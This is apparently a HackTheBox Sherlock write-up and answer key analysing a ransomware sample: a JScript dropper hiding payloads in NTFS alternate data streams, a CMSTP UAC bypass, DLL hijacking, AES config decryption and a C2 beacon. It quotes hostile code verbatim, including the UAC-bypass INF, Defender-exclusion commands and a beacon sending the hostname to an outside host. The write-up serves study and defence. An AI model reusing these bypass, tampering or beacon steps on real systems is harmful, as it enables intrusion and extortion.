---
title: "HackTheBox — Lockpick4.0 (Sherlock)"
machine: "Lockpick4.0"
image: /machines/lockpick4.png
platform: "HackTheBox"
kind: "sherlock"
difficulty: "Insane"
os: "Windows"
date: "2026-12-21"
tags: ["sherlock", "dfir", "malware-analysis", "windows", "ransomware", "redbadger", "uac-bypass", "cmstp", "dll-search-order-hijacking", "aes", "winhttp", "mitre-attack"]
summary: "An Insane Windows malware-analysis Sherlock: a JScript dropper hides a signed Microsoft LOLBin and a ransomware DLL in NTFS alternate data streams, a PowerShell/cmstp UAC bypass elevates with S-1-5-32-544, and the ServiceCrtMain DLL unpacks an AES-encrypted JSON config, beacons to api.ltchealthcare.co:5000/connect, and encrypts documents to .evil."
---

## Overview

**Lockpick4.0** is an Insane Windows malware-analysis / ransomware-response Sherlock. Forela.org's Windows systems are hit by the **Red Badger** ransomware. The only evidence provided is a small 10 MiB NTFS volume called `defenderscan.vhdx`, recovered from the incident. It contains a weaponised JScript file (`defenderscan.js`), a convincing IT "security verification" notice (`ReadMe.txt`), two **NTFS alternate data streams** hidden inside the script, and deleted copies of the dropped binaries.

The chain is a complete, well-engineered intrusion:

1. `defenderscan.js` first writes the decoy image `redbadger.webp`, then base64-decodes a PowerShell script and runs it hidden through `powershell.exe -ExecutionPolicy Bypass ... Invoke-Expression`.
2. The PowerShell loader checks for local/domain administrator group membership using `whoami /groups` and the SID **`S-1-5-32-544`**. If the user is an admin but not elevated, it stages an INF file and runs `cmstp.exe /au` to jump the UAC prompt (**T1218.003**, System Binary Proxy Execution: CMSTP).
3. Elevated, it adds Microsoft Defender exclusions, copies the two hidden ADS payloads out as **`msmpeng.exe`** (a signed Microsoft binary) and **`mpsvc.dll`** (the ransomware), runs the signed EXE, and deletes both files.
4. `msmpeng.exe` imports `mpsvc.dll!ServiceCrtMain`, so the signed binary side-loads the malicious DLL. The export **`ServiceCrtMain`** is the final payload entry point.
5. `mpsvc.dll` implements three anti-debugging techniques (ending with a `SetUnhandledExceptionFilter` + `int3` breakpoint trick), unpacks an AES-256-CBC encrypted JSON configuration from its own RCDATA resource, reports the victim hostname and passphrase to **`api.ltchealthcare.co:5000/connect`**, encrypts documents in the user's profile folders to the **`.evil`** extension, and opens an HTML ransom note pointing to the Red Badger Tor portal.

Everything below was obtained by static analysis only. The malware was never executed on the analysis host.

## Answers at a glance

| # | Task | Answer |
|---|---|---|
| 1 | MD5 hash of the first file the ransomware writes to disk | `2c92c3905a8b978787e83632739f7071` (`redbadger.webp`) |
| 2 | String used to check local administrator privileges | `S-1-5-32-544` |
| 3 | MITRE ATT&CK ID for the privilege-elevation technique | `T1218.003` |
| 4 | Full name of the signer of the abused signed binary | `Microsoft Corporation` |
| 5 | Final payload's entry point function | `ServiceCrtMain` |
| 6 | Anti-debugging techniques count and API of the final technique | `3, SetUnhandledExceptionFilter` |
| 7 | Targeted extensions in config order | `.doc, .docx, .xls, .xlsx, .ppt, .pptx, .pdf, .txt, .csv, .rtf` |
| 8 | FQDN of the ransomware server | `api.ltchealthcare.co` |
| 9 | MITRE ATT&CK ID used to run the final payload | `T1574.001` |
| 10 | Full URL including port of the customer service portal | `yrwm7tdvrtejpx7ogfhax2xuxkqejp2qjb634qwwyoyabkt2eydssrad.onion:9001` |
| 11 | File extension used for newly encrypted files | `.evil` |

## Artifact and extraction

`LockPick4.0.zip` (SHA-256 `a4985d5e2c0dc4e4a71d59f5569f36f2d0a4f7803e307c1a65ccecb0c0b5514b`) is protected with the usual Sherlock password `hacktheblue` and contains two files:

```text
LockPick4.0/DANGER.txt      warnings + the password for the nested archive
LockPick4.0/malware.zip      SHA-256 20163aa5c85bb53942c21b08c40d775516d2a3e0199d22695f2c299b58f9d239
```

`DANGER.txt` gives the nested password `&PD8LhraU1hz` for `malware.zip`. Inside is `defenderscan.vhdx` (SHA-256 `abd983827f6c32f2f6619831332e540a497cd9989529a75fd69ef07e59257d7b`), a GPT VHDX with a 10 MiB virtual disk. Convert it to raw and inspect it read-only with The Sleuth Kit:

```bash
mkdir lockpick && cd lockpick
7z x -p'hacktheblue' ~/Downloads/LockPick4.0.zip && cd LockPick4.0
7z x -p'&PD8LhraU1hz' malware.zip
qemu-img convert -O raw defenderscan.vhdx disk.raw
mmls disk.raw
fls -rp -o 128 disk.raw
```

The GPT basic data partition starts at sector 128 and is formatted NTFS (volume label `New Volume`, serial `F6B255CCB255924B`). Listing it shows the original staging directory plus recoverable deleted entries:

```text
r/r 36-128-1:    defenderscan.js          (128,293 bytes, unnamed $DATA)
r/r 36-128-3:    defenderscan.js:lolbin   (24,864 bytes, ADS "lolbin")
r/r 36-128-25:   defenderscan.js:payload  (360,448 bytes, ADS "payload")
r/r 37-128-3:    ReadMe.txt
-/r * 42-128-3:  redbadger.webp           (deleted)
-/r * 43-128-3:  msmpeng.exe              (deleted)
-/r * 44-128-3:  mpsvc.dll                (deleted)
-/r * 45-128-3:  msmpeng.exe              (deleted, stale)
-/r * 46-128-3:  mpsvc.dll                (deleted, stale)
```

Extract the main file and both named streams by attribute:

```bash
icat -o 128 disk.raw 36-128-1  > defenderscan.js
icat -o 128 disk.raw 36-128-3  > lolbin.bin       # ADS "lolbin"  -> dropped msmpeng.exe
icat -o 128 disk.raw 36-128-25 > payload.bin      # ADS "payload" -> dropped mpsvc.dll
icat -o 128 disk.raw 42-128-3  > redbadger.webp   # deleted decoy image
icat -o 128 disk.raw 37-128-3  > ReadMe.txt
```

| Artifact | Size | MD5 | SHA-256 |
|---|---|---|---|
| `defenderscan.js` | 128,293 | `648c1a7e04b6260065115f93a760a354` | `0fbb0dbcefd64bd68b73ac0cc347d4b8f684565c929c2005f660697dd3ea72ba` |
| `lolbin.bin` → `msmpeng.exe` | 24,864 | `c5a8ce5ec5bec57370e86b209b493022` | `9644bca5827c1296342a06497ad27b54d0329c05526f69f54b1a73a59cde592b` |
| `payload.bin` → `mpsvc.dll` | 360,448 | `b24477e3bbe52adc94e86cab196d011d` | `a141bc7fcc7fa2631ffadbadf852d554e449f30f7d0ac282ed08932d06360a5d` |
| `redbadger.webp` | 89,292 | `2c92c3905a8b978787e83632739f7071` | `9ee911d22e88d12bcd068b37550080d9a80fef72d0e879bfc0d7ec28434adf88` |
| `ReadMe.txt` | 1,053 | `c0a8b83f3e477e66df3b99a2a2ed073b` | `d56a8e702a4ba06b812ff22d2959c2b8819c8b2ccc33cf9224497b6a277dc709` |

The deleted entry 43 (`msmpeng.exe`) hashes identically to the `lolbin` ADS and entry 44 (`mpsvc.dll`) identically to `payload` ADS. Entries 45/46 are older/stale deleted copies whose content no longer matches (their clusters were partly reused or zeroed) and are not needed.

`ReadMe.txt` is the social-engineering lure: a fake "IT Security Team Notice" telling the Forela user to double-click `defenderscan.js` to "verify and ensure the security integrity of your workstation".

## 1. First file written by the dropper (Task 1)

`defenderscan.js` is a 73-line JScript with two enormous base64 strings. The very first thing it does is instantiate `Scripting.FileSystemObject`, then decode `b64img` through an `MSXml2.DOMDocument` Base64 node and write it with an `ADODB.Stream`:

```javascript
var binData = b642str(b64img);     // b64img = 89,292-byte WebP
var fname = "redbadger.webp";
bin2file(binData, fname);          // writes the file first
// ... only afterwards does it decode b64s into PowerShell
```

The decoded bytes are a valid 1024×1024 WebP image; their MD5 is **`2c92c3905a8b978787e83632739f7071`**, identical to the deleted `redbadger.webp` recovered from MFT entry 42. The image is later shown twice in the HTML ransom note as the "Red Badger" badge.

- **Task 1:** `2c92c3905a8b978787e83632739f7071`

After writing the image, the script decodes `b64s` into a second-stage script, prepends `$currentFilename`/`$currentDirectory`, writes it to a random temp filename in the script directory, runs it hidden, and deletes the temp file:

```javascript
var cmd = "powershell.exe -ExecutionPolicy Bypass -Command \"& {";
cmd += " $scrContent = Get-Content -Path '" + tmpFilePath + "' -Raw;";
cmd += " Invoke-Expression $scrContent";
cmd += " }\"";
sh.Run(cmd, 0, true);              // 0 = hidden window, wait
f.DeleteFile(tmpFilePath);
```

The decoded PowerShell (`stage1.ps1`, 5,498 bytes, MD5 `406ea6b5f1e48acf063de5e03603f714`) uses Tolkien-themed function and variable names, but its logic is straightforward.

## 2. Administrator check and UAC bypass (Tasks 2–3)

The loader first asks whether the current user belongs to the local Administrators or Domain Admins group by parsing `whoami /groups`:

```powershell
$whoamiGroups = whoami /groups
$isInLocalAdmins  = $whoamiGroups -match "S-1-5-32-544"
$isInDomainAdmins = $whoamiGroups -match "Domain Admins"
return $isInLocalAdmins -or $isInDomainAdmins
```

The local Administrators group is identified by its well-known SID, **`S-1-5-32-544`**.

- **Task 2:** `S-1-5-32-544`

A second check (`Test-MordorElevation`) uses `[Security.Principal.WindowsPrincipal]...[WindowsBuiltInRole]::Administrator` to see whether the token is already elevated. If the user is an admin but the process is not elevated, `Bypass-GondorGate` performs a **CMSTP UAC bypass**:

```powershell
Function Set-ScrollOfEru {
    $ScrollLocation = "$env:temp\ScrollOfEru.inf"
    $ScrollContent = @"
[version]
Signature=`$chicago`$
AdvancedINF=2.5

[DefaultInstall]
CustomDestination=CustInstDestSectionAllUsers
RunPreSetupCommands=RunPreSetupCommandsSection

[RunPreSetupCommandsSection]
wscript.exe `"$currentDirectory`"`"$currentFilename`"
taskkill /IM cmstp.exe /F

[CustInstDestSectionAllUsers]
49000,49001=AllUSer_LDIDSection, 7

[AllUSer_LDIDSection]
"HKLM", "SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\CMMGR32.EXE", "ProfileInstallPath", "%UnexpectedError%", ""

[Strings]
ServiceName="CorpVPN"
ShortSvcName="CorpVPN"
"@
    $ScrollContent | Out-File $ScrollLocation -Encoding ASCII
}
```

It then launches the auto-elevated signed binary `c:\windows\system32\cmstp.exe /au %TEMP%\ScrollOfEru.inf`, waits for the `cmstp` window, brings it to the foreground, and sends `{ENTER}` with `System.Windows.Forms.SendKeys`. CMSTP processes the attacker INF at high integrity and its `RunPreSetupCommands` section relaunches `wscript.exe` on the original script elevated, then kills CMSTP. MITRE ATT&CK maps abuse of the signed `cmstp.exe` binary to **T1218.003 — System Binary Proxy Execution: CMSTP** (CMSTP is also a known UAC-bypass vehicle; the sibling entry T1548.002 is Bypass User Account Control).

- **Task 3:** `T1218.003`

## 3. The signed LOLBin and the final payload (Tasks 4–5)

When running elevated, the script resolves four base64 names:

| Variable | Base64 | Decoded meaning |
|---|---|---|
| `$frodo` | `bXNtcGVuZy5leGU=` | `msmpeng.exe` |
| `$samwise` | `bXBzdmMuZGxs` | `mpsvc.dll` |
| `$aragorn` | `ZGVmZW5kZXJzY2FuLmpzOmxvbGJpbg==` | `defenderscan.js:lolbin` |
| `$legolas` | `ZGVmZW5kZXJzY2FuLmpzOnBheWxvYWQ=` | `defenderscan.js:payload` |

It first blinds Defender to the directory and process:

```powershell
Add-MpPreference -ExclusionProcess $gandalf      # "msmpeng.exe"
Add-MpPreference -ExclusionPath (Get-Item .).FullName
```

Then it copies the hidden alternate data streams out as ordinary files, starts the EXE, and removes both files afterwards:

```powershell
$gandalfContent = Get-Content $currentDirectory\$boromir -Encoding Byte -ReadCount 0   # :lolbin
Set-Content $currentDirectory\$gandalf  -Encoding Byte -Value $gandalfContent          # msmpeng.exe
$aragornContent = Get-Content $currentDirectory\$gimli   -Encoding Byte -ReadCount 0    # :payload
Set-Content $currentDirectory\$aragorn  -Encoding Byte -Value $aragornContent           # mpsvc.dll
$proc = Start-Process $currentDirectory\$gandalf -Wait
Remove-Item $currentDirectory\$gandalf
Remove-Item $currentDirectory\$aragorn
```

That explains why the binaries only survive as deleted MFT entries in the triage image, and why the two ADS names are `lolbin` and `payload`.

### 3.1 `msmpeng.exe` — signed loader

`lolbin.bin` is a 24,864-byte PE32+ x86-64 GUI executable. Its version resource claims to be Microsoft's Antimalware Service Executable (`MsMpEng.exe`, file version `4.8.10240.16384`, PDB `MsMpEng.pdb`). More importantly it carries an embedded Authenticode PKCS#7 signature. Extracting the `WIN_CERTIFICATE` blob at file offset `0x2000` (DER starts at `0x2008`) and printing the certificates shows the signer chain:

```text
Subject: C=US, ST=Washington, L=Redmond, O=Microsoft Corporation, OU=MOPR, CN=Microsoft Corporation
Issuer:  C=US, ST=Washington, L=Redmond, O=Microsoft Corporation, CN=Microsoft Code Signing PCA
Timestamp Subject: ... CN=Microsoft Time-Stamp Service
```

The full signer name is **Microsoft Corporation**. The binary is a genuine Microsoft-signed executable repurposed as a LOLBin; it imports almost nothing from `KERNEL32.dll` beyond CRT stubs and has one non-system import: **`mpsvc.dll!ServiceCrtMain`**. Windows resolves that DLL from the application directory first, so dropping the malicious `mpsvc.dll` beside the signed EXE makes the trusted binary load and call attacker code.

- **Task 4:** `Microsoft Corporation`

### 3.2 `mpsvc.dll` — Red Badger ransomware

`payload.bin` is a 360,448-byte PE32+ DLL (x86-64), compiled timestamp `0x66AB51E1` (`2024-08-01 09:14:09 UTC`), MD5 `b24477e3bbe52adc94e86cab196d011d`. Its debug directory leaks the developer path:

```text
E:\repos\ransomsvc\WindowsClient\x64\Release\mpsvc.pdb
```

It exports a single symbol:

```text
ordinal 1  ServiceCrtMain  RVA 0x25B00  VA 0x180025B00
```

The PE's `AddressOfEntryPoint` is the MSVC CRT startup at RVA `0x2815C`, but the function actually invoked as the ransomware entry point by the signed `msmpeng.exe` import thunk is the exported **`ServiceCrtMain`** at `0x180025B00`. That function validates the environment, unpacks its configuration, contacts the C2, encrypts files, and launches the ransom note.

- **Task 5:** `ServiceCrtMain`

## 4. Anti-debugging implementation (Task 6)

`ServiceCrtMain` implements **three** anti-debugging / anti-analysis techniques before unpacking anything:

1. **`IsDebuggerPresent` API check.** The very first call in `ServiceCrtMain` is `IsDebuggerPresent()`; a non-zero result jumps straight to `exit(0)`.
2. **Parent-process validation via Toolhelp snapshot.** It calls `GetCurrentProcessId`, `CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS)`, `Process32FirstW`/`Process32NextW`, finds its own `PROCESSENTRY32W`, obtains its parent PID, enumerates to that parent and compares the image name with `L"powershell.exe"` using `_wcsicmp`. Anything other than the expected PowerShell parent exits silently. This is the anti-debugging/anti-sandbox "parent process" check and ties directly to the hidden PowerShell loader above.
3. **Breakpoint-exception trick using `SetUnhandledExceptionFilter`.** `ServiceCrtMain` calls `FUN_180001EB0`, which installs an exception filter with `SetUnhandledExceptionFilter(UnhandledExceptionFilter)` and then executes an `int3` (`0xCC`) breakpoint. If a debugger consumes the breakpoint and execution falls through, the stub returns non-zero (`AL=1`) and `ServiceCrtMain` calls `exit(0)`. Without a debugger the exception path returns zero and the ransomware continues. This final technique leverages the Windows API function **`SetUnhandledExceptionFilter`**.

- **Task 6:** `3, SetUnhandledExceptionFilter`

## 5. Unpacking the configuration (Tasks 7, 10, 11)

After the anti-debug gauntlet, `ServiceCrtMain` calls `FUN_180025F40`. That routine calls `GetModuleHandleA("mpsvc.dll")`, `FindResourceW(..., 101, 10)` and `LoadResource`/`LockResource`/`SizeofResource` to copy the **RCDATA resource id 101** (2,464 bytes). It then passes the buffer to `FUN_180007150`, which decrypts it with Windows CNG (`bcrypt.dll`):

- `BCryptOpenAlgorithmProvider(&hAlg, L"AES", ...)`
- the first **0x20 bytes are the AES-256 key**, the next **0x10 bytes are the IV**
- `BCryptGenerateSymmetricKey` with the 32-byte key, then `BCryptDecrypt` over the remaining 2,416 bytes using the 16-byte IV.

The embedded blob therefore starts with:

```text
key = 0f11cf8549e95519fc25f4ae47a5a1c179b9c320c645cab68650df906bb12de8
iv  = c38aa5a174068a7ffc63a1a63e8f319b
ct  = 2416 bytes (RVA resource 101 minus 48-byte header)
```

Decrypting with AES-256-CBC yields a clean JSON configuration (with trailing NUL padding):

```bash
K=0f11cf8549e95519fc25f4ae47a5a1c179b9c320c645cab68650df906bb12de8
IV=c38aa5a174068a7ffc63a1a63e8f319b
openssl enc -aes-256-cbc -d -K "$K" -iv "$IV" -nopad -in rsrc_payload.enc -out config.json
```

```json
{
  "userFolders": [
    "%USERPROFILE%\\Desktop",
    "%USERPROFILE%\\Documents",
    "%USERPROFILE%\\Downloads",
    "%USERPROFILE%\\Music",
    "%USERPROFILE%\\Pictures",
    "%USERPROFILE%\\Videos"
  ],
  "fileExtensions": [
    ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx",
    ".pdf", ".txt", ".csv", ".rtf"
  ],
  "html_content": "<base64 of the ransom note HTML>"
}
```

The `fileExtensions` array is stored in exactly that order. The ransomware only targets documents in the six user-profile folders above (not `.exe`, images, archives or media).

- **Task 7:** `.doc, .docx, .xls, .xlsx, .ppt, .pptx, .pdf, .txt, .csv, .rtf`

### 5.1 The ransom note and customer-service portal (Task 10)

The `html_content` value base64-decodes to `note.html` (MD5 `0b589fa99513c0588913df779afc19bc`). It is a black/green "RANSOMWARE DEMAND NOTICE" page showing `redbadger.webp` on both sides of the title and the message:

```html
<div class="message">We have encrypted your data and exfiltrated critical files.
Please browse to <span style="font-family: monospace;">yrwm7tdvrtejpx7ogfhax2xuxkqejp2qjb634qwwyoyabkt2eydssrad.onion:9001</span>
using your choice of TOR browser to communicate with the RedBadger customer service department. Thank you.</div>
```

The portal address is a 56-character v3 onion host on port `9001`. The accepted answer is the address with its port exactly as shown in the note (no `http://` prefix):

- **Task 10:** `yrwm7tdvrtejpx7ogfhax2xuxkqejp2qjb634qwwyoyabkt2eydssrad.onion:9001`

### 5.2 Encryption routine and `.evil` extension (Task 11)

`FUN_180017380` walks the config's `userFolders`. For each folder it expands the `%USERPROFILE%` environment variable (`ExpandEnvironmentStringsA`), checks the directory exists, iterates recursively with C++ `recursive_directory_iterator`, extracts each file's extension and compares it against the `fileExtensions` array. On a match it calls `FUN_180003690`.

`FUN_180003690` opens the target with `std::ifstream`, reads the whole file, opens `BCryptOpenAlgorithmProvider(L"AES")`, derives a symmetric key, calls `BCryptEncrypt` once to size the output and again to encrypt the buffer, then writes the ciphertext to a new output path. That path is produced by `FUN_180004080`, which takes the original wide filename and appends a lazily decrypted global string. Six tiny TLS-guard initializer functions each decode their literal with a repeating XOR; the relevant one (`FUN_1800011C0` / `FUN_180004F80`) XORs bytes `23 b6 3f 4c 29 73` with the little-endian key `0d d3 49 25 45 73 61 65` (`0x656173452549D30D`):

```text
23^0d=2e '.'   b6^d3=65 'e'   3f^49=76 'v'
4c^25=69 'i'   29^45=6c 'l'   73^73=00
```

The appended extension is **`.evil`**, so e.g. `report.docx` is written out as `report.docx.evil`.

- **Task 11:** `.evil`

## 6. Command-and-control beacon (Tasks 8–9)

### 6.1 Decoding the hidden network strings

The DLL hides its network indicators in the same TLS-guard initializers. Six "type B" initializer functions (`FUN_1800010C0`, `FUN_180001330`, `FUN_1800015A0`, `FUN_180001810`, `FUN_180001A80`, `FUN_180001CF0`) load the same 21 obfuscated bytes into thread-local storage, call `FUN_180003500` to XOR them with the repeating little-endian key `0x91219B1FF7F5F1D5`, and store the result in a global `std::string`:

```text
cipher: b4 81 9c d9 73 ef 42 f9 b0 90 99 83 77 f8 40 e3 b0 df 96 98 1f
key:    d5 f1 f5 f7 1f 9b 21 91 d5 f1 f5 f7 1f 9b 21 91 d5 f1 f5 f7 1f
plain:  a  p  i  .  l  t  c  h  e  a  l  t  h  c  a  r  e  .  c  o \0
```

That decodes to **`api.ltchealthcare.co`**. The "type A" initializers similarly XOR eight bytes with `87 c7 a3 93 a5 cd ab` to produce the passphrase `sebh24` used in the beacon JSON.

- **Task 8:** `api.ltchealthcare.co`

### 6.2 The HTTP beacon

`ServiceCrtMain`, after unpacking the JSON config, constructs an `HTTPComms` object (vftable at `0x1800560A0`) and calls three virtual methods:

- `FUN_18001A0D0` → `WinHttpOpen(L"A WinHTTP Example Program/1.0", ...)`
- `FUN_18001A110` → `GetComputerNameA`, then formats JSON:
  ```json
  "passphrase":"sebh24",
   "hostname":"<victim hostname>"
  ```
- `FUN_18001A510` → `WinHttpConnect(hSession, L"api.ltchealthcare.co", 5000, 0)`, `WinHttpOpenRequest(..., L"POST", L"/connect", ...)` with `Content-Type: application/json`, `WinHttpSendRequest`, `WinHttpReceiveResponse`, then reads the server response in a loop (`WinHttpQueryDataAvailable`/`WinHttpReadData`) and passes it to another virtual handler. In other words the ransomware registers with `http://api.ltchealthcare.co:5000/connect`, sending the hard-coded passphrase and the infected computer name before encryption.

### 6.3 How the final payload runs (Task 9)

The signed Microsoft executable is dropped as `msmpeng.exe`; the malicious DLL is dropped beside it as `mpsvc.dll`. The EXE's import table directly names `mpsvc.dll!ServiceCrtMain`, so Windows' loader resolves the DLL from the executable's directory and calls the attacker export inside the trusted process. This is **DLL search-order hijacking**, MITRE ATT&CK **T1574.001 — Hijack Execution Flow: DLL Search Order Hijacking**. The closely related T1574.002 (DLL Side-Loading) describes the same signed-binary-plus-malicious-DLL pattern, but HTB expects the `.001` ID for this question.

- **Task 9:** `T1574.001`

## 7. After encryption: the ransom note

Finally `FUN_1800266F0` writes the decrypted note as `note.html` into the targeted locations, and `FUN_180026920` drops the user's browser to show it full-screen: it calls `system("taskkill /F /IM msedge.exe")` and then `ShellExecuteA(NULL, "open", "msedge.exe", "--start-fullscreen ...note.html", NULL, SW_SHOWNORMAL)`. The whole attack is designed to look like an alarming but legitimate notice from Red Badger's "customer service department".

## End-to-end attack chain

```text
Forela user opens ReadMe.txt -> runs defenderscan.js (wscript)
  |
  +-- 1. writes redbadger.webp (MD5 2c92c3905a8b978787e83632739f7071)   [Task 1]
  +-- 2. base64 -> stage1.ps1 -> hidden powershell.exe -ExecutionPolicy Bypass -Command Invoke-Expression
         |
         +-- whoami /groups  -> matches S-1-5-32-544 / Domain Admins     [Task 2]
         +-- not elevated -> writes %TEMP%\ScrollOfEru.inf
         |     cmstp.exe /au ScrollOfEru.inf -> SendKeys ENTER       [Task 3: T1218.003]
         |     INF RunPreSetupCommands: wscript.exe defenderscan.js -> elevated
         +-- elevated:
               Add-MpPreference -ExclusionProcess msmpeng.exe
               Add-MpPreference -ExclusionPath .
               copy defenderscan.js:lolbin  -> msmpeng.exe (Microsoft Corporation signed) [Task 4]
               copy defenderscan.js:payload -> mpsvc.dll                     [Task 5]
               Start-Process msmpeng.exe -Wait
               Remove-Item msmpeng.exe, mpsvc.dll
                  |
                  +-- msmpeng.exe imports mpsvc.dll!ServiceCrtMain           [Task 5, Task 9: T1574.001]
                        |
                        +-- anti-debug: IsDebuggerPresent
                        |     parent process must be powershell.exe (Toolhelp32)
                        |     SetUnhandledExceptionFilter + int3            [Task 6]
                        +-- load RCDATA 101, AES-256-CBC decrypt JSON config
                        |     fileExtensions = .doc,.docx,.xls,.xlsx,.ppt,.pptx,.pdf,.txt,.csv,.rtf [Task 7]
                        |     html_content -> Red Badger note -> onion:9001 [Task 10]
                        +-- WinHttpOpen -> POST http://api.ltchealthcare.co:5000/connect [Task 8]
                        |     {"passphrase":"sebh24","hostname":"<host>"}
                        +-- recurse Desktop/Documents/Downloads/Music/Pictures/Videos
                        |     BCryptEncrypt matching files -> append .evil     [Task 11]
                        +-- taskkill msedge.exe; msedge --start-fullscreen note.html
```

## Defensive takeaways

- **Patch or remove `cmstp.exe` on endpoints that do not need it**, or block its execution via AppLocker/WDAC; monitor `cmstp.exe /au` with `.inf` files in `%TEMP%` (T1218.003).
- **Treat writes to NTFS alternate data streams as suspicious.** A `.js` file carrying 24 KB and 360 KB named streams (`:lolbin`, `:payload`) is a classic smuggling technique; Sysmon Event ID 15 (FileCreateStreamHash) and EDR ADS telemetry surface it.
- **Alert on Defender configuration changes.** `Add-MpPreference -ExclusionProcess msmpeng.exe` and `-ExclusionPath .` from a script are high-severity tampering events (and should be restricted to authorised management tooling).
- **Watch for signed Microsoft binaries executing from user-writable directories.** `msmpeng.exe` in Downloads/Temp is not the real Defender service; verify the canonical path (`C:\ProgramData\Microsoft\Windows Defender\Platform\...`), parent process and loaded modules. A trusted EXE importing a DLL from the same user directory is textbook search-order hijacking (T1574.001).
- **Block egress to `api.ltchealthcare.co` and TOR on corporate networks**, and hunt for `POST /connect` with a JSON body containing `passphrase` and `hostname`.
- **Back up and monitor the six user-profile folders** for mass rename/write activity to `.evil`, and look for `taskkill /F /IM msedge.exe` immediately followed by `msedge.exe --start-fullscreen ...note.html`.
- For responders: static analysis of the VHDX and DLLs is sufficient to extract the full configuration, IOCs and crypto details without ever running the sample. YARA rules should focus on the ADS names, the `ServiceCrtMain` export, the PDB path `E:\repos\ransomsvc\WindowsClient\x64\Release\mpsvc.pdb`, the `A WinHTTP Example Program/1.0` user-agent and the `.evil` extension.

## References

- HackTheBox — Lockpick4.0 Sherlock: <https://app.hackthebox.com/sherlocks/Lockpick4.0>
- MITRE ATT&CK — T1218.003 System Binary Proxy Execution: CMSTP: <https://attack.mitre.org/techniques/T1218/003/>
- MITRE ATT&CK — T1574.001 Hijack Execution Flow: DLL Search Order Hijacking: <https://attack.mitre.org/techniques/T1574/001/>
- MITRE ATT&CK — T1548.002 Bypass User Account Control: <https://attack.mitre.org/techniques/T1548/002/>
